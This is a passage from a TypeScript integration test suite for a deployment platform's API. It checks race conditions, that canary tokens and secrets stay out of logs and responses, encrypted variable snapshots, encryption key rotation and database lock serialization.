      expect((conflictKey.body as ApiErrorResponse).error.code).toBe('IDEMPOTENCY_KEY_CONFLICT');

      // Concurrent cancellation requests serialize cleanly
      const [c1, c2] = await Promise.all([
        request(app)
          .post(`/api/v1/projects/${project.id}/deployments/${id1}/cancel`)
          .set('Authorization', `Bearer ${owner.accessToken}`)
          .send({ reason: 'Race cancel 1' }),
        request(app)
          .post(`/api/v1/projects/${project.id}/deployments/${id1}/cancel`)
          .set('Authorization', `Bearer ${owner.accessToken}`)
          .send({ reason: 'Race cancel 2' }),
      ]);
      expect(c1.status).toBe(200);
      expect(c2.status).toBe(200);
      const cd1 = (c1.body as ApiSuccessResponse<DeploymentDTO>).data;
      const cd2 = (c2.body as ApiSuccessResponse<DeploymentDTO>).data;
      expect(cd1.status).toBe('CANCELLED');
      expect(cd2.status).toBe('CANCELLED');
      expect(cd1.cancelledAt).toBe(cd2.cancelledAt);
    });

    it('rejects stale in-flight creation if repository is unlinked, installation suspended, or environment deleted during GitHub HTTP', async () => {
      const owner = await registerUser('race-owner');
      const project = await createProject(owner.accessToken, 'In-Flight Race Project');
      const repoId = createUniqueBigIntId();

      let raceAction: (() => Promise<void>) | null = null;
      const mock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'race-repo' }],
        commits: { main: { sha: 'dddddddddddddddddddddddddddddddddddddddd' } },
        onCommitResolveCall: async () => {
          if (raceAction) {
            const action = raceAction;
            raceAction = null;
            await action();
          }
        },
      });
      const { app } = buildAppWithGitHubFetch(mock.fetchFn);

      const { installation } = await seedActiveInstallationAndSelectRepo({
        appInstance: app,
        ownerId: owner.id,
        ownerToken: owner.accessToken,
        projectId: project.id,
        repoId,
      });

      const env = (
        (
          await request(app)
            .post(`/api/v1/projects/${project.id}/environments`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ type: 'PRODUCTION', name: 'Production', slug: 'production', branch: 'main' })
        ).body as ApiSuccessResponse<ProjectEnvironmentDTO>
      ).data;

      // Race 1: Installation suspended mid-flight while commit resolves
      raceAction = async () => {
        await gitHubInstallationRepository.updateLifecycle(installation.id, {
          status: 'SUSPENDED',
          suspendedAt: new Date(),
        });
      };
      const suspendRace = await request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: env.id });
      expect(suspendRace.status).toBe(409);
      expect((suspendRace.body as ApiErrorResponse).error.code).toBe(
        'GITHUB_INSTALLATION_NOT_ACTIVE',
      );

      // Reactivate installation for Race 2
      await gitHubInstallationRepository.updateLifecycle(installation.id, {
        status: 'ACTIVE',
        suspendedAt: null,
      });

      // Race 2: Environment deleted mid-flight
      raceAction = async () => {
        await request(app)
          .delete(`/api/v1/projects/${project.id}/environments/${env.id}`)
          .set('Authorization', `Bearer ${owner.accessToken}`);
      };
      const envDeleteRace = await request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: env.id });
      expect(envDeleteRace.status).toBe(404);
      expect((envDeleteRace.body as ApiErrorResponse).error.code).toBe('ENVIRONMENT_NOT_FOUND');

      // Re-create env for Race 3: Repository unlinked mid-flight
      const env2 = (
        (
          await request(app)
            .post(`/api/v1/projects/${project.id}/environments`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ type: 'PREVIEW', name: 'Preview', slug: 'preview', branch: 'main' })
        ).body as ApiSuccessResponse<ProjectEnvironmentDTO>
      ).data;

      raceAction = async () => {
        await request(app)
          .delete(`/api/v1/projects/${project.id}/github/repository`)
          .set('Authorization', `Bearer ${owner.accessToken}`);
      };
      const unlinkRace = await request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: env2.id });
      expect(unlinkRace.status).toBe(409);
      expect((unlinkRace.body as ApiErrorResponse).error.code).toBe(
        'PROJECT_GITHUB_REPOSITORY_NOT_SELECTED',
      );

      // No orphan deployments created across all three races
      const count = await prisma.deployment.count({ where: { projectId: project.id } });
      expect(count).toBe(0);
    });

    it('never leaks GitHub installation tokens in Pino logs during deployment flows', async () => {
      const owner = await registerUser('log-deploy-owner');
      const project = await createProject(owner.accessToken, 'Deployment Log Safety Project');
      const repoId = createUniqueBigIntId();
      const canaryToken = 'ghs_CANARY_DEPLOYMENT_TOKEN_DO_NOT_LOG_987';

      const mock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'log-repo' }],
        commits: { main: { sha: 'eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee', message: 'safe commit' } },
        tokenSecret: canaryToken,
      });
      const { app } = buildAppWithGitHubFetch(mock.fetchFn);

      await seedActiveInstallationAndSelectRepo({
        appInstance: app,
        ownerId: owner.id,
        ownerToken: owner.accessToken,
        projectId: project.id,
        repoId,
      });

      const env = (
        (
          await request(app)
            .post(`/api/v1/projects/${project.id}/environments`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ type: 'PRODUCTION', name: 'Production', slug: 'production', branch: 'main' })
        ).body as ApiSuccessResponse<ProjectEnvironmentDTO>
      ).data;

      const infoSpy = vi.spyOn(logger, 'info');
      const warnSpy = vi.spyOn(logger, 'warn');
      const errorSpy = vi.spyOn(logger, 'error');

      try {
        const res = await request(app)
          .post(`/api/v1/projects/${project.id}/deployments`)
          .set('Authorization', `Bearer ${owner.accessToken}`)
          .send({ environmentId: env.id });
        expect(res.status).toBe(201);

        const allLogs = [...infoSpy.mock.calls, ...warnSpy.mock.calls, ...errorSpy.mock.calls]
          .map((args) => JSON.stringify(args))
          .join('\n');

        expect(allLogs).not.toContain(canaryToken);
      } finally {
        infoSpy.mockRestore();
        warnSpy.mockRestore();
        errorSpy.mockRestore();
      }
    });
  });

  describe('Encrypted Environment Variable Snapshots & Key Rotation Audit', () => {
    it('captures immutable deployment-AAD encrypted snapshots that survive variable edits/renames/deletions and environment deletion without leaking secrets or ciphertexts', async () => {
      const owner = await registerUser('env-snap-owner');
      const project = await createProject(owner.accessToken, 'Env Snapshot Survival Project');
      const repoId = createUniqueBigIntId();
      const sha = '1234567890abcdef1234567890abcdef12345678';

      const mock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'env-snap-repo', defaultBranch: 'main' }],
        commits: { main: { sha, message: 'snapshot commit' } },
      });
      const { app, deploymentService } = buildAppWithGitHubFetch(mock.fetchFn);

      await seedActiveInstallationAndSelectRepo({
        appInstance: app,
        ownerId: owner.id,
        ownerToken: owner.accessToken,
        projectId: project.id,
        repoId,
      });

      const env = (
        (
          await request(app)
            .post(`/api/v1/projects/${project.id}/environments`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ type: 'PRODUCTION', name: 'Production', slug: 'production', branch: 'main' })
        ).body as ApiSuccessResponse<ProjectEnvironmentDTO>
      ).data;

      const secretV1 = 'CANARY_DB_PASSWORD_V1_9988';
      const plainV1 = 'https://v1.api.shipit.local';

      const var1Res = await request(app)
        .post(`/api/v1/projects/${project.id}/environments/${env.id}/variables`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ key: 'DB_PASSWORD', value: secretV1, isSecret: true });
      expect(var1Res.status).toBe(201);
      const var1Id = (var1Res.body as ApiSuccessResponse<{ id: string }>).data.id;

      const var2Res = await request(app)
        .post(`/api/v1/projects/${project.id}/environments/${env.id}/variables`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ key: 'PUBLIC_URL', value: plainV1, isSecret: false });
      expect(var2Res.status).toBe(201);

      const infoSpy = vi.spyOn(logger, 'info');
      const warnSpy = vi.spyOn(logger, 'warn');
      const errorSpy = vi.spyOn(logger, 'error');

      let deploymentId = '';
      try {
        const createRes = await request(app)
          .post(`/api/v1/projects/${project.id}/deployments`)
          .set('Authorization', `Bearer ${owner.accessToken}`)
          .send({ environmentId: env.id });
        expect(createRes.status).toBe(201);
        const deployment = (createRes.body as ApiSuccessResponse<DeploymentDTO>).data;
        deploymentId = deployment.id;

        // Fetch DB snapshot rows directly
        const snapshotRows = await prisma.deploymentEnvironmentVariable.findMany({
          where: { deploymentId, projectId: project.id },
          orderBy: { key: 'asc' },
        });
        expect(snapshotRows).toHaveLength(2);

        const dbPassSnap = snapshotRows.find((r) => r.key === 'DB_PASSWORD')!;
        const pubUrlSnap = snapshotRows.find((r) => r.key === 'PUBLIC_URL')!;

        expect(dbPassSnap.isSecret).toBe(true);
        expect(dbPassSnap.encryptedValue).toMatch(/^v1:/);
        expect(dbPassSnap.encryptedValue).not.toContain(secretV1);
        expect(pubUrlSnap.encryptedValue).toMatch(/^v1:/);
        expect(pubUrlSnap.encryptedValue).not.toContain(plainV1);

        // Must fail decryption under old 'env-var' AAD or mismatched deploymentId/key
        expect(() =>
          encryptionService.decrypt(
            {
              encryptedValue: dbPassSnap.encryptedValue,
              encryptionKeyId: dbPassSnap.encryptionKeyId,
            },
            {
              kind: 'env-var',
              projectId: project.id,
              environmentId: env.id,
              key: 'DB_PASSWORD',
            },
          ),
        ).toThrowError(SecretDecryptionFailedError);

        expect(() =>
          encryptionService.decrypt(
            {
              encryptedValue: dbPassSnap.encryptedValue,
              encryptionKeyId: dbPassSnap.encryptionKeyId,
            },
            {
              kind: 'deployment-env-var',
              projectId: project.id,
              deploymentId: crypto.randomUUID(),
              key: 'DB_PASSWORD',
            },
          ),
        ).toThrowError(SecretDecryptionFailedError);

        // Verify neither secrets nor ciphertexts appear in deployment API responses or logs
        const detailRes = await request(app)
          .get(`/api/v1/projects/${project.id}/deployments/${deploymentId}`)
          .set('Authorization', `Bearer ${owner.accessToken}`);
        expect(detailRes.status).toBe(200);

        const listRes = await request(app)
          .get(`/api/v1/projects/${project.id}/deployments`)
          .set('Authorization', `Bearer ${owner.accessToken}`);
        expect(listRes.status).toBe(200);

        const serializedResponses = [
          JSON.stringify(createRes.body),
          JSON.stringify(detailRes.body),
          JSON.stringify(listRes.body),
        ].join('\n');

        expect(serializedResponses).not.toContain(secretV1);
        expect(serializedResponses).not.toContain(plainV1);
        expect(serializedResponses).not.toContain(dbPassSnap.encryptedValue);
        expect(serializedResponses).not.toContain(pubUrlSnap.encryptedValue);

        const allLogs = [...infoSpy.mock.calls, ...warnSpy.mock.calls, ...errorSpy.mock.calls]
          .map((args) => JSON.stringify(args))
          .join('\n');
        expect(allLogs).not.toContain(secretV1);
        expect(allLogs).not.toContain(plainV1);
        expect(allLogs).not.toContain(dbPassSnap.encryptedValue);
        expect(allLogs).not.toContain(pubUrlSnap.encryptedValue);
      } finally {
        infoSpy.mockRestore();
        warnSpy.mockRestore();
        errorSpy.mockRestore();
      }

      // 1. Mutate variable value and rename key in the mutable environment
      const patchVarRes = await request(app)
        .patch(`/api/v1/projects/${project.id}/environments/${env.id}/variables/${var1Id}`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ key: 'DB_PASSWORD_ROTATED', value: 'NEW_VALUE_B_MUST_NOT_AFFECT_SNAPSHOT' });
      expect(patchVarRes.status).toBe(200);

      // Snapshot retains original key & V1 secret value
      const afterVarEdit = await deploymentService.resolveDeploymentVariablesForExecution(
        project.id,
        deploymentId,
      );
      expect(afterVarEdit).toEqual([
        { key: 'DB_PASSWORD', isSecret: true, value: secretV1 },
        { key: 'PUBLIC_URL', isSecret: false, value: plainV1 },
      ]);

      // 2. Delete the entire environment (cascading project_environment_variables and setting environmentId = null)
      const deleteEnvRes = await request(app)
        .delete(`/api/v1/projects/${project.id}/environments/${env.id}`)
        .set('Authorization', `Bearer ${owner.accessToken}`);
      expect(deleteEnvRes.status).toBe(200);

      const postDeleteEnvVars = await prisma.projectEnvironmentVariable.count({
        where: { projectId: project.id },
      });
      expect(postDeleteEnvVars).toBe(0);

      const afterEnvDeleteDeployment = await prisma.deployment.findUniqueOrThrow({
        where: { id: deploymentId },
      });
      expect(afterEnvDeleteDeployment.environmentId).toBeNull();

      // Queued deployment still retains & decrypts exact original variables!
      const afterEnvDelete = await deploymentService.resolveDeploymentVariablesForExecution(
        project.id,
        deploymentId,
      );
      expect(afterEnvDelete).toEqual([
        { key: 'DB_PASSWORD', isSecret: true, value: secretV1 },
        { key: 'PUBLIC_URL', isSecret: false, value: plainV1 },
      ]);
    });

    it('serializes concurrent variable updates vs deployment creation and supports encryption key rotation + fail-closed missing keys', async () => {
      const owner = await registerUser('rot-conc-owner');
      const project = await createProject(owner.accessToken, 'Snapshot Rotation & Concurrency');
      const repoId = createUniqueBigIntId();
      const sha = '9999888877776666555544443333222211110000';

      const mock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'rot-repo', defaultBranch: 'main' }],
        commits: { main: { sha, message: 'rotation commit' } },
      });

      const k1Encryption = createSecretEncryptionService(
        parseSecretEncryptionEnv({
          ENV_VAR_ENCRYPTION_KEY: TEST_ENCRYPTION_KEY,
          ENV_VAR_ENCRYPTION_KEY_ID: 'k1',
        }),
      );
      const { app: k1App, deploymentService: k1DeploymentService } = buildAppWithGitHubFetch(
        mock.fetchFn,
        k1Encryption,
      );

      await seedActiveInstallationAndSelectRepo({
        appInstance: k1App,
        ownerId: owner.id,
        ownerToken: owner.accessToken,
        projectId: project.id,
        repoId,
      });

      const env = (
        (
          await request(k1App)
            .post(`/api/v1/projects/${project.id}/environments`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ type: 'PRODUCTION', name: 'Production', slug: 'production', branch: 'main' })
        ).body as ApiSuccessResponse<ProjectEnvironmentDTO>
      ).data;

      const vA = (
        (
          await request(k1App)
            .post(`/api/v1/projects/${project.id}/environments/${env.id}/variables`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ key: 'SERVICE_A', value: 'v1-a', isSecret: true })
        ).body as ApiSuccessResponse<{ id: string }>
      ).data;

      await request(k1App)
        .post(`/api/v1/projects/${project.id}/environments/${env.id}/variables`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ key: 'SERVICE_B', value: 'v1-b', isSecret: true });

      // Concurrent variable update & deployment creation serialize cleanly without partial snapshots
      const [patchRes, depRes] = await Promise.all([
        request(k1App)
          .patch(`/api/v1/projects/${project.id}/environments/${env.id}/variables/${vA.id}`)
          .set('Authorization', `Bearer ${owner.accessToken}`)
          .send({ value: 'v2-a' }),
        request(k1App)
          .post(`/api/v1/projects/${project.id}/deployments`)
          .set('Authorization', `Bearer ${owner.accessToken}`)
          .send({ environmentId: env.id }),
      ]);
      expect(patchRes.status).toBe(200);
      expect(depRes.status).toBe(201);
      const depUnderK1 = (depRes.body as ApiSuccessResponse<DeploymentDTO>).data;

      const resolvedK1 = await k1DeploymentService.resolveDeploymentVariablesForExecution(
        project.id,
        depUnderK1.id,
      );
      expect(resolvedK1.map((v) => v.key)).toEqual(['SERVICE_A', 'SERVICE_B']);
      expect(['v1-a', 'v2-a']).toContain(resolvedK1.find((v) => v.key === 'SERVICE_A')?.value);
      expect(resolvedK1.find((v) => v.key === 'SERVICE_B')?.value).toBe('v1-b');

      // Rotate key ring: k2 active + k1 retained in ENV_VAR_ENCRYPTION_PREVIOUS_KEYS
      const rotatedEncryption = createSecretEncryptionService(
        parseSecretEncryptionEnv({
          ENV_VAR_ENCRYPTION_KEY: TEST_ENCRYPTION_KEY_V2,
          ENV_VAR_ENCRYPTION_KEY_ID: 'k2',
          ENV_VAR_ENCRYPTION_PREVIOUS_KEYS: `k1:${TEST_ENCRYPTION_KEY}`,
        }),
      );
      const { app: rotatedApp, deploymentService: rotatedDeploymentService } =
        buildAppWithGitHubFetch(mock.fetchFn, rotatedEncryption);

      // Existing k1 deployment remains decryptable after rotating to k2
      const oldDepResolvedAfterRotation =
        await rotatedDeploymentService.resolveDeploymentVariablesForExecution(
          project.id,
          depUnderK1.id,
        );
      expect(oldDepResolvedAfterRotation).toEqual(resolvedK1);

      // New deployment created under k2 automatically upgrades snapshot rows to k2
      const dep2Res = await request(rotatedApp)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: env.id });
      expect(dep2Res.status).toBe(201);
      const depUnderK2 = (dep2Res.body as ApiSuccessResponse<DeploymentDTO>).data;

      const dep2Snaps = await prisma.deploymentEnvironmentVariable.findMany({
        where: { deploymentId: depUnderK2.id },
      });
      expect(dep2Snaps).toHaveLength(2);
      expect(dep2Snaps.every((s) => s.encryptionKeyId === 'k2')).toBe(true);

      // Once k1 is removed from configured keys, depUnderK2 (created under k2) stays decryptable,
      // whereas untouched depUnderK1 snapshots require prior re-encryption or retaining k1 in PREVIOUS_KEYS
      const k2OnlyEncryption = createSecretEncryptionService(
        parseSecretEncryptionEnv({
          ENV_VAR_ENCRYPTION_KEY: TEST_ENCRYPTION_KEY_V2,
          ENV_VAR_ENCRYPTION_KEY_ID: 'k2',
        }),
      );
      const { deploymentService: k2OnlyDeploymentService } = buildAppWithGitHubFetch(
        mock.fetchFn,
        k2OnlyEncryption,
      );
      const resolvedK2Only = await k2OnlyDeploymentService.resolveDeploymentVariablesForExecution(
        project.id,
        depUnderK2.id,
      );
      expect(resolvedK2Only.find((v) => v.key === 'SERVICE_A')?.value).toBe('v2-a');

      await expect(
        k2OnlyDeploymentService.resolveDeploymentVariablesForExecution(project.id, depUnderK1.id),
      ).rejects.toThrowError(SecretEncryptionKeyUnavailableError);

      // Missing encryption key configuration fails closed (503) when environment has variables
      const unconfiguredEncryption = createSecretEncryptionService(parseSecretEncryptionEnv({}));
      const { app: unconfiguredApp } = buildAppWithGitHubFetch(mock.fetchFn, unconfiguredEncryption);
      const failClosedRes = await request(unconfiguredApp)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: env.id });
      expect(failClosedRes.status).toBe(503);
      expect((failClosedRes.body as ApiErrorResponse).error.code).toBe(
        'SECRET_ENCRYPTION_NOT_CONFIGURED',
      );
    });

    it('deterministically serializes concurrent POST create, PATCH update/rename, and DELETE against deployment snapshot capture in both directions', async () => {
      const owner = await registerUser('det-conc-owner');
      const project = await createProject(
        owner.accessToken,
        'Deterministic Variable Lock Concurrency',
      );
      const repoId = createUniqueBigIntId();
      const sha = 'abcdefabcdefabcdefabcdefabcdefabcdefabcd';

      const mock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'det-conc-repo', defaultBranch: 'main' }],
        commits: { main: { sha, message: 'deterministic lock commit' } },
      });

      const gate = {
        holdNextDecrypt: false,
        signalInsideTxLock: null as (() => void) | null,
      };
      const instrumentedEncryption: SecretEncryptionProvider = {
        isConfigured: () => encryptionService.isConfigured(),
        getActiveKeyId: () => encryptionService.getActiveKeyId(),
        encrypt: (plaintext, context) => encryptionService.encrypt(plaintext, context),
        decrypt: (payload, context) => {
          if (gate.holdNextDecrypt && context.kind !== 'deployment-env-var') {
            gate.holdNextDecrypt = false;
            gate.signalInsideTxLock?.();
          }
          return encryptionService.decrypt(payload, context);
        },
        needsReencryption: (id) => encryptionService.needsReencryption(id),
      };

      const { app, deploymentService } = buildAppWithGitHubFetch(
        mock.fetchFn,
        instrumentedEncryption,
      );

      await seedActiveInstallationAndSelectRepo({
        appInstance: app,
        ownerId: owner.id,
        ownerToken: owner.accessToken,
        projectId: project.id,
        repoId,
      });

      const env = (
        (
          await request(app)
            .post(`/api/v1/projects/${project.id}/environments`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ type: 'PRODUCTION', name: 'Production', slug: 'production', branch: 'main' })
        ).body as ApiSuccessResponse<ProjectEnvironmentDTO>
      ).data;

      // Seed initial variables V_KEEP and V_DELETE
      const keepRes = await request(app)
        .post(`/api/v1/projects/${project.id}/environments/${env.id}/variables`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ key: 'V_KEEP', value: 'initial-keep', isSecret: true });
      expect(keepRes.status).toBe(201);
      const keepId = (keepRes.body as ApiSuccessResponse<{ id: string }>).data.id;

      const deleteRes = await request(app)
        .post(`/api/v1/projects/${project.id}/environments/${env.id}/variables`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ key: 'V_DELETE', value: 'initial-delete', isSecret: true });
      expect(deleteRes.status).toBe(201);
      const deleteId = (deleteRes.body as ApiSuccessResponse<{ id: string }>).data.id;

      // Direction 1: Competing transaction holds project_environments FOR UPDATE while performing
      // insert (POST equivalent), rename+update (PATCH equivalent), and delete (DELETE equivalent).
      // Deployment creation MUST stay blocked until commit and then observe ALL post-commit changes cleanly.
      let markEnvLocked!: () => void;
      const envLockedPromise = new Promise<void>((resolve) => {
        markEnvLocked = resolve;
      });
      let releaseEnvTx!: () => void;
      const releaseEnvTxPromise = new Promise<void>((resolve) => {
        releaseEnvTx = resolve;
      });

      const mutationTxPromise = prisma.$transaction(async (tx) => {
        await tx.$queryRaw`
          SELECT id FROM projects WHERE id = ${project.id}::uuid FOR UPDATE
        `;
        await tx.$queryRaw`
          SELECT id FROM project_environments WHERE id = ${env.id}::uuid AND project_id = ${project.id}::uuid FOR UPDATE
        `;
        markEnvLocked();
        await releaseEnvTxPromise;

        const insertedEnc = encryptionService.encrypt('inserted-val', {
          kind: 'env-var',
          projectId: project.id,
          environmentId: env.id,
          key: 'V_INSERTED',
        });
        await tx.projectEnvironmentVariable.create({
          data: {
            projectId: project.id,
            environmentId: env.id,
            key: 'V_INSERTED',
            isSecret: true,
            encryptedValue: insertedEnc.encryptedValue,
            encryptionKeyId: insertedEnc.encryptionKeyId,
            createdByUserId: owner.id,
            updatedByUserId: owner.id,
          },
        });

        const renamedEnc = encryptionService.encrypt('updated-val', {
          kind: 'env-var',
          projectId: project.id,
          environmentId: env.id,
          key: 'V_RENAMED',
        });
        await tx.projectEnvironmentVariable.update({
          where: { id: keepId },
          data: {
            key: 'V_RENAMED',
            encryptedValue: renamedEnc.encryptedValue,
            encryptionKeyId: renamedEnc.encryptionKeyId,
            updatedByUserId: owner.id,
          },
        });

        await tx.projectEnvironmentVariable.delete({ where: { id: deleteId } });
      });

      await envLockedPromise;

      let depCompletedEarly = false;
      const deploymentReqPromise = request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: env.id })
        .then((res) => {
          depCompletedEarly = true;
          return res;
        });

      // Give event loop & PostgreSQL lock waiter enough time to verify deploymentReqPromise blocks cleanly
      await new Promise((resolve) => setTimeout(resolve, 120));
      expect(depCompletedEarly).toBe(false);

      releaseEnvTx();
      await mutationTxPromise;

      const dep1Http = await deploymentReqPromise;
      expect(dep1Http.status).toBe(201);
      const dep1 = (dep1Http.body as ApiSuccessResponse<DeploymentDTO>).data;

      const dep1Vars = await deploymentService.resolveDeploymentVariablesForExecution(
        project.id,
        dep1.id,
      );
      // Must observe complete committed set (no V_DELETE, no pre-rename V_KEEP, both V_INSERTED & V_RENAMED)
      expect(dep1Vars).toEqual([
        { key: 'V_INSERTED', isSecret: true, value: 'inserted-val' },
        { key: 'V_RENAMED', isSecret: true, value: 'updated-val' },
      ]);

      // Direction 2: Competing transaction stages a rollback while deployment creation waits on lock ->
      // deployment creation must observe zero uncommitted changes
      let markRollbackTxLocked!: () => void;
      const rollbackLockedPromise = new Promise<void>((resolve) => {
        markRollbackTxLocked = resolve;
      });
      let triggerRollback!: () => void;
      const triggerRollbackPromise = new Promise<void>((resolve) => {
        triggerRollback = resolve;
      });

      const rollbackTxPromise = prisma
        .$transaction(async (tx) => {
          await tx.$queryRaw`
            SELECT id FROM projects WHERE id = ${project.id}::uuid FOR UPDATE
          `;
          await tx.$queryRaw`
            SELECT id FROM project_environments WHERE id = ${env.id}::uuid AND project_id = ${project.id}::uuid FOR UPDATE
          `;
          const phantomEnc = encryptionService.encrypt('uncommitted-phantom', {
            kind: 'env-var',
            projectId: project.id,
            environmentId: env.id,
            key: 'V_PHANTOM',
          });
          await tx.projectEnvironmentVariable.create({
            data: {
              projectId: project.id,
              environmentId: env.id,
              key: 'V_PHANTOM',
              isSecret: true,
              encryptedValue: phantomEnc.encryptedValue,
              encryptionKeyId: phantomEnc.encryptionKeyId,
              createdByUserId: owner.id,
              updatedByUserId: owner.id,
            },
          });
          markRollbackTxLocked();
          await triggerRollbackPromise;
          throw new Error('Intentional rollback after phantom insert');
        })
        .catch(() => undefined);

      await rollbackLockedPromise;

      let dep2CompletedEarly = false;
      const dep2ReqPromise = request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: env.id })
        .then((res) => {
          dep2CompletedEarly = true;
          return res;
        });

      await new Promise((resolve) => setTimeout(resolve, 100));
      expect(dep2CompletedEarly).toBe(false);
      triggerRollback();
      await rollbackTxPromise;

      const dep2Http = await dep2ReqPromise;
      expect(dep2Http.status).toBe(201);
      const dep2 = (dep2Http.body as ApiSuccessResponse<DeploymentDTO>).data;

      const dep2Vars = await deploymentService.resolveDeploymentVariablesForExecution(
        project.id,
        dep2.id,
      );
      expect(dep2Vars).toEqual([
        { key: 'V_INSERTED', isSecret: true, value: 'inserted-val' },
        { key: 'V_RENAMED', isSecret: true, value: 'updated-val' },
      ]);

      // Direction 3: Concurrent HTTP POST variable creation & DELETE variable during deployment snapshot capture.
      // Attach .then() immediately so Supertest dispatches the HTTP request concurrently.
      const insertedRow = await prisma.projectEnvironmentVariable.findUniqueOrThrow({
        where: {
          environmentId_key: { environmentId: env.id, key: 'V_INSERTED' },
        },
      });

      let markInsideDeployTx!: () => void;
      const insideDeployTxPromise = new Promise<void>((resolve) => {
        markInsideDeployTx = resolve;
      });
      gate.holdNextDecrypt = true;
      gate.signalInsideTxLock = markInsideDeployTx;

      const deploy3Promise = request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: env.id })
        .then((res) => res);

      await insideDeployTxPromise;

      const [httpPostVarRes, httpDelVarRes] = await Promise.all([
        request(app)
          .post(`/api/v1/projects/${project.id}/environments/${env.id}/variables`)
          .set('Authorization', `Bearer ${owner.accessToken}`)
          .send({ key: 'V_AFTER_CONCURRENT_POST', value: 'post-val', isSecret: true }),
        request(app)
          .delete(
            `/api/v1/projects/${project.id}/environments/${env.id}/variables/${insertedRow.id}`,
          )
          .set('Authorization', `Bearer ${owner.accessToken}`),
      ]);

      const dep3Http = await deploy3Promise;
      expect(dep3Http.status).toBe(201);
      expect(httpPostVarRes.status).toBe(201);
      expect(httpDelVarRes.status).toBe(200);

      const dep3Vars = await deploymentService.resolveDeploymentVariablesForExecution(
        project.id,
        (dep3Http.body as ApiSuccessResponse<DeploymentDTO>).data.id,
      );
      // Deployment 3 had already acquired projects + project_environments FOR UPDATE before HTTP POST/DELETE,
      // so it cleanly captured pre-POST/pre-DELETE committed state (never a half-applied state)
      expect(dep3Vars).toEqual([
        { key: 'V_INSERTED', isSecret: true, value: 'inserted-val' },
        { key: 'V_RENAMED', isSecret: true, value: 'updated-val' },
      ]);
    });
  });
});
